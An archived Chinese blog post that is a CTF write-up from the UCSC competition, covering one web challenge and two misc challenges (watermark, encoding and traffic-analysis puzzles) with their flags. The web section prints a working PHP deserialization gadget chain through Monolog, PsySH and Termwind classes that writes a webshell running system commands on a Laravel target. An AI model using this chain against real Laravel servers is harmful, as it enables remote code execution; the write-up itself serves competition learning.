---
title: UCSC战果
author: 伊卡洛维奇
blog_name: Ikalovic@Hexo
blog_url: https://lunereal.1kal0vic.top/
source_url: https://lunereal.1kal0vic.top/2025/04/20/UCSC%E6%88%98%E6%9E%9C
published_at: '2025-04-20'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- -web
summary: 又是当town in go的一次。 不过这次算不算我web ak了（总共4题，我睡一觉起来没了3道，莫名其妙ak了） 做过来感觉misc的图片隐写还是博大精深，遇到两张jpg图片，未知隐写强如怪物，拼尽全力也无法战胜，花了一个下午的时间填充我的妙妙小工具还是没有弄出来。
  在这里致谢一下我传奇的密码手，一人2k分带我们杀...
license: 版权归原作者所有
content_hash: sha256:4ea936c5e792f125983751fe248737eb9b02482f1beb18d1f6662902328912d2
---

> **原文标题**：UCSC战果
> **作者 / 博客**：伊卡洛维奇（[Ikalovic@Hexo](https://lunereal.1kal0vic.top/)）
> **原文链接**：<https://lunereal.1kal0vic.top/2025/04/20/UCSC%E6%88%98%E6%9E%9C>
> **发布日期**：2025-04-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

又是当town in go的一次。

不过这次算不算我web ak了（总共4题，我睡一觉起来没了3道，莫名其妙ak了）

做过来感觉misc的图片隐写还是博大精深，遇到两张jpg图片，未知隐写强如怪物，拼尽全力也无法战胜，花了一个下午的时间填充我的妙妙小工具还是没有弄出来。

在这里致谢一下我传奇的密码手，一人2k分带我们杀进了前50，膜拜。

# web

### **ezLaravel-ucsc**

由题目可知，是laravel漏洞,通过dirsearch扫描出题目源码，百度查询以后找到**<https://xz.aliyun.com/news/14564> **,浏览后写出payload如下:

``

```
<?php
namespace Termwind\ValueObjects{
    Class Styles{
        private array $textModifiers;
        private array $properties;
        public function __construct(){
            $this->textModifiers = ["file_put_contents"];
            $this->properties = ["styles"=>"<?php system('ls /'); ?>", "parentStyles"=>0];
        }
    }
}
namespace Termwind\Components{
    use Termwind\ValueObjects\Styles;
    abstract Class Element{
        protected string $content;
        protected Styles $styles;
        public function __construct()
        {
            $this->content = 'testtesttest.php';
            $this->styles = new Styles();
        }
    }
    Class Hr extends Element{}
}
namespace Psy\Readline\Hoa{
    use Termwind\Components\Hr;

    abstract Class Stream{
        protected $_bucket;
        public function __construct(){
            $this->_bucket = [new Hr()];
        }
    }
    Class FileRead extends Stream {}
}

namespace Monolog\Handler{
    use Psy\Readline\Hoa\FileRead;
    Class GroupHandler{
        protected array $handlers;
        public function __construct(){
            $this->handlers = [new FileRead()];
        }
    }
}

namespace {
    $obj = new Monolog\Handler\GroupHandler();
    echo base64_encode(serialize($obj));
}
```

将生成的payload通过get传参str访问/public/index.php后再访问/public/testtesttest.php,找到文件flag.sh,

![图片](./images/01.webp)

将上述代码的system(‘ls /‘)改为system(‘cat /flag.sh’),再次生成payload传参后发现了flag.php地址，

![图片](./images/02.webp)

访问/var/www/html/flag.php得到结果。

# MISC

### **three-ucsc**

下载附件，发现是三个附件，先解part1，发现是java盲水印，用B神工具直接还原。

![图片](./images/03.webp)

解part2，打开文件后发现是2进制字符串，bintool解密得

![图片](./images/04.webp)

***LS4uLi4tIC0uLS4gLiAtLS0uLiAtLS0tLiAtLi4uLi0gLi4uLi0gLS4uIC0uLi4uIC0uLi4gLS4uLi4tIC0tLS4uIC4uLi0tIC0tLS0tIC4gLS4uLi4t***

base64解密得***-….- -.-. . —.. —-. -….- ….- -.. -…. -… -….- —.. …– —– . -….-***

摩斯密码解密得到part2：***-CE89-4D6B-830E-***

解密part3，发现是需要流量分析得到压缩包的密码。

上CTF-NetA一把梭

![图片](./images/05.webp)

找到可疑包，用wireshark追踪得到

![misc4](./images/06.webp)

经过尝试发现密码是thinkbell,解压得到part3:***5d0cb5695077***

最终连接得到flag：***flag{8f02d3e7-ce89-4d68-830e-5d0cb5695077}***

### **USB-ucsc**

流量分析，上CTF-NetA一把梭

![misc5](./images/07.webp)

得到flag:***flag{ebdfea9b-3469-41c7-9070-d7833ecc610}***
